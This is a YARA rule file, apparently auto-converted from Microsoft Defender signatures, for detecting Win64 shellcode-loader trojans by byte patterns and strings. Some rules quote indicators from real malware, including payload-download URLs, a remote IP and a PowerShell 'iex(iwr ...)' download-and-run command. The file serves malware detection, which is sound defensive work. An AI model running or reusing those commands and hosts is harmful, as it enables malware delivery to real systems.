rule Trojan_Win64_ShellcodeLoader_MKV_2147942741_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/ShellcodeLoader.MKV!MTB"
        threat_id = "2147942741"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "ShellcodeLoader"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "5"
        strings_accuracy = "Low"
    strings:
        $x_5_1 = {0f b6 1e 32 18 48 8b 95 58 02 00 00 48 83 ec 20 48 89 f9 e8 12 a3 00 00 48 83 c4 20 88 18 48 8b 9d ?? ?? ?? ?? 48 83 c3 01 b8 56 e9 d3 fd 3d e3 8d 0c 15 0f 8e}  //weight: 5, accuracy: Low
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_ShellcodeLoader_AJZ_2147944327_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/ShellcodeLoader.AJZ!MTB"
        threat_id = "2147944327"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "ShellcodeLoader"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "5"
        strings_accuracy = "High"
    strings:
        $x_5_1 = {48 89 c8 49 f7 e0 48 c1 ea 03 48 8d 04 92 48 89 ca 48 01 c0 48 29 c2 41 0f b6 04 11 30 04 0e 48 83 c1 01 48 81 f9 00 02 00 00 75 d4}  //weight: 5, accuracy: High
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_ShellcodeLoader_NOV_2147950131_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/ShellcodeLoader.NOV!MTB"
        threat_id = "2147950131"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "ShellcodeLoader"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "5"
        strings_accuracy = "Low"
    strings:
        $x_5_1 = {33 d2 48 8b 4c 24 70 48 8b c1 48 8b 4c 24 78 48 f7 f1 48 8b c2 48 8d 0d 88 ed 00 00 0f be 04 01 48 8b 4c 24 30 48 8b 94 24 ?? ?? ?? ?? 0f b6 0c 11 33 c8 8b c1 48 63 4c 24 28 48 8b 54 24 30 88 04 0a e9}  //weight: 5, accuracy: Low
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_ShellcodeLoader_AN_2147952413_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/ShellcodeLoader.AN!MTB"
        threat_id = "2147952413"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "ShellcodeLoader"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "3"
        strings_accuracy = "High"
    strings:
        $x_1_1 = "ShellcodeLoader" ascii //weight: 1
        $x_1_2 = "latestumang.netlify.app/shellcode.bin" ascii //weight: 1
        $x_1_3 = "Sleep" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_ShellcodeLoader_TRX_2147953142_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/ShellcodeLoader.TRX!MTB"
        threat_id = "2147953142"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "ShellcodeLoader"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "1"
        strings_accuracy = "Low"
    strings:
        $x_1_1 = {ff c0 89 44 24 ?? 48 8d 8c 24 ?? ?? ?? ?? e8 ?? ?? ?? ?? 39 44 24 ?? 73 ?? 0f b6 05 ?? ?? ?? ?? 89 44 24 ?? 8b 44 24 ?? 8b d0 48 8d 8c 24 ?? ?? ?? ?? e8 ?? ?? ?? ?? 48 89 44 24 ?? 48 8b 44 24 ?? 0f b6 00 88 44 24 ?? 0f b6 44 24 ?? 33 44 24 ?? 48 8b 4c 24 ?? 88 01 eb}  //weight: 1, accuracy: Low
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_ShellcodeLoader_SYJ_2147953784_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/ShellcodeLoader.SYJ!MTB"
        threat_id = "2147953784"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "ShellcodeLoader"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "1"
        strings_accuracy = "High"
    strings:
        $x_1_1 = {0f b6 04 3c 48 89 fb 89 c1 01 f0 99 41 f7 f9 48 63 c2 8a 14 04 48 89 c6 88 14 3c 88 0c 04 02 0c 3c 0f b6 c9 8a 04 0c 43 30 04 02 49 ff c0 eb}  //weight: 1, accuracy: High
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_ShellcodeLoader_TRK_2147956235_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/ShellcodeLoader.TRK!MTB"
        threat_id = "2147956235"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "ShellcodeLoader"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "1"
        strings_accuracy = "Low"
    strings:
        $x_1_1 = {43 0f b6 4c 1a ?? 4c 8b 83 ?? ?? ?? ?? b8 ?? ?? ?? ?? 49 ff c2 f7 e9 03 d1 c1 fa ?? 8b c2 c1 e8 ?? 03 d0 b8 ?? ?? ?? ?? 69 d2 ?? ?? ?? ?? 2b ca f7 ef 80 c1 ?? 43 30 0c 08 c1 fa ?? 8b cf}  //weight: 1, accuracy: Low
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_ShellcodeLoader_AHB_2147958343_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/ShellcodeLoader.AHB!MTB"
        threat_id = "2147958343"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "ShellcodeLoader"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "60"
        strings_accuracy = "Low"
    strings:
        $x_30_1 = {06 00 48 8b 85 ?? ?? ?? 00 0f b7 08 81 f1 ?? ?? 00 00 0f b6 40 02 35 ?? 00 00 00 66 09 c8}  //weight: 30, accuracy: Low
        $x_20_2 = "[-] Failed to find 'mov rcx, r8' pattern" ascii //weight: 20
        $x_10_3 = "[+] Searching for syscall" ascii //weight: 10
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_ShellcodeLoader_IUY_2147958473_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/ShellcodeLoader.IUY!MTB"
        threat_id = "2147958473"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "ShellcodeLoader"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "3"
        strings_accuracy = "High"
    strings:
        $x_1_1 = "62.60.226.248:5553/may.bin" ascii //weight: 1
        $x_1_2 = "vivolt\\x64\\Release\\vivolt.pdb" ascii //weight: 1
        $x_1_3 = "\\OneDrive" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_ShellcodeLoader_AHC_2147959272_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/ShellcodeLoader.AHC!MTB"
        threat_id = "2147959272"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "ShellcodeLoader"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "50"
        strings_accuracy = "Low"
    strings:
        $x_30_1 = {44 89 eb 83 e3 ?? c1 eb ?? 44 89 ed 83 e5 ?? c1 ed ?? 45 89 ee 41 83 e6 ?? 41 c1 ee ?? 45 89 ec 41}  //weight: 30, accuracy: Low
        $x_20_2 = {f3 43 0f 6f 04 02 f3 42 ?? ?? ?? ?? ?? ?? ?? ?? 66 0f ef c8 48 83 c0 ?? f3 43 0f 7f 0c 01 49 83 c0 ?? 48 39 c1 75}  //weight: 20, accuracy: Low
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_ShellcodeLoader_PGSE_2147963308_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/ShellcodeLoader.PGSE!MTB"
        threat_id = "2147963308"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "ShellcodeLoader"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "5"
        strings_accuracy = "High"
    strings:
        $x_5_1 = "powershell -c \"iex(iwr -Uri '91.92.240.219' -UseBasicParsing)" ascii //weight: 5
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_ShellcodeLoader_LR_2147964560_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/ShellcodeLoader.LR!MTB"
        threat_id = "2147964560"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "ShellcodeLoader"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "30"
        strings_accuracy = "High"
    strings:
        $x_30_1 = {8b c3 ff c3 80 34 38 89 3b 5c 24 50 72}  //weight: 30, accuracy: High
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_ShellcodeLoader_LR_2147964560_1
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/ShellcodeLoader.LR!MTB"
        threat_id = "2147964560"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "ShellcodeLoader"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "30"
        strings_accuracy = "High"
    strings:
        $x_20_1 = {34 15 41 88 03 49 ff c3 41 8a 03 84 c0}  //weight: 20, accuracy: High
        $x_10_2 = {48 83 ec 50 48 8d 45 20 c7 45 20 75 00 72 00 48 89 45 d8 48 8d 55 d8 48 8d 45 28 c7 45 24 6c 00 00 00 48 89 45 e0 41 b8 04 00 00 00 48 8d 45 18 c7 45 28 6d 00 6f 00 48 89 45 e8 48 8d 45 d0 48 89 45 f0 c7 45 2c 6e 00 00 00 c7 45 18 2e 00 00 00 c7 45 d0 64 00 6c 00 c7 45 d4 6c 00 00 00}  //weight: 10, accuracy: High
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_ShellcodeLoader_LR_2147964560_2
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/ShellcodeLoader.LR!MTB"
        threat_id = "2147964560"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "ShellcodeLoader"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "30"
        strings_accuracy = "High"
    strings:
        $x_20_1 = {48 0f af c8 48 89 c8 48 c1 e8 1b 48 31 c8 48 b9 eb 11 31 13 bb 49 d0 94 48 0f af c8 48 b8 6e 0e 15 53 b3 72 a9 a4 48 31 c8 48 c1 e9 1f 48 8d bc 24 88 00 00 00 48 33 c1 48 89 07 48 8b 17 48 8b ce}  //weight: 20, accuracy: High
        $x_10_2 = {41 8b c3 49 0f af c0 48 c1 e8 2d 69 c0 10 27 00 00 44 89 dd 48 89 d3 b9 71 44 49 1f 2b e8 81 f1 61 63 49 1f 31 d2 41 8b c3 f7 f1}  //weight: 10, accuracy: High
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_ShellcodeLoader_RR_2147966533_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/ShellcodeLoader.RR!MTB"
        threat_id = "2147966533"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "ShellcodeLoader"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "3"
        strings_accuracy = "High"
    strings:
        $x_1_1 = {8b 0b 8b c1 83 e1 3f c1 f8 06 6b f1 38 8b 4d 14 c1 e9 10 8b 14 85 80 90 4d 00 32 4c 32 2d 80 e1 01 30 4c 32 2d f6 45 f4 48 75}  //weight: 1, accuracy: High
        $x_1_2 = "cnsezstezxod" ascii //weight: 1
        $x_1_3 = "aqyevidgmianjqbiwdjpfdtra" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_ShellcodeLoader_AHA_2147967543_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/ShellcodeLoader.AHA!MTB"
        threat_id = "2147967543"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "ShellcodeLoader"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "30"
        strings_accuracy = "High"
    strings:
        $x_30_1 = {44 0f b6 c0 48 8b 44 24 10 48 8b 4c 24 08 0f b6 14 08 44 31 c2 88 14 08 44 0f b6 44 24 27 48 8b 44 24 10 48 8b 4c 24 08 0f b6 14 08 44 31 c2 88 14 08}  //weight: 30, accuracy: High
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_ShellcodeLoader_AKP_2147967736_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/ShellcodeLoader.AKP!MTB"
        threat_id = "2147967736"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "ShellcodeLoader"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "3"
        strings_accuracy = "High"
    strings:
        $x_1_1 = "Failed to write to mailslot" ascii //weight: 1
        $x_1_2 = "sample_mailslot" ascii //weight: 1
        $x_1_3 = "iorlzupoahui" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_ShellcodeLoader_LRN_2147976674_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/ShellcodeLoader.LRN!MTB"
        threat_id = "2147976674"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "ShellcodeLoader"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "21"
        strings_accuracy = "High"
    strings:
        $x_1_1 = "Accidentally opened a black hole, fixing...Polishing the pixels..." ascii //weight: 1
        $x_2_2 = "Press CTRL+P to activate Item Picker and debug-break in item call-stack." ascii //weight: 2
        $x_3_3 = "Ready to Inject" ascii //weight: 3
        $x_4_4 = "Injection successful." ascii //weight: 4
        $x_5_5 = "\\User\\Desktop\\Simple-Manual-Map-Injector-master\\Simple-Manual-Map-Injector-master\\x64\\Release\\Injector-x64" ascii //weight: 5
        $x_6_6 = "HyperVisor Loaded" ascii //weight: 6
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_ShellcodeLoader_AT_2147980633_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/ShellcodeLoader.AT!MTB"
        threat_id = "2147980633"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "ShellcodeLoader"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "1"
        strings_accuracy = "Low"
    strings:
        $x_1_1 = {0f b6 54 04 ?? 31 d1 83 f1 e8 88 4c 04 ?? 48 ff c0 89 d1 90 48 83 f8 ?? 7c}  //weight: 1, accuracy: Low
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_ShellcodeLoader_AB_2147983413_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/ShellcodeLoader.AB!MTB"
        threat_id = "2147983413"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "ShellcodeLoader"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "7"
        strings_accuracy = "High"
    strings:
        $x_6_1 = {41 8b 10 49 03 d2 33 c9 0f b6 02 0f 1f 44 00 00 c1 c9 0d 48 8d 52 01 0f be c0 03 c8 0f b6 02 84 c0 75 ed 81 f9 b8 0a 4c 53 75 1b 42 8b 4c 13 1c 41 0f b7 11 49 03 ca 8b 3c 91 49 03 fa 48 89 7c 24 70 66 45 03 de 49 83 c0 04 49 83 c1 02 66 45 85 db 75 ac}  //weight: 6, accuracy: High
        $x_1_2 = "?ReflectiveLoader@@YA_KXZ" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

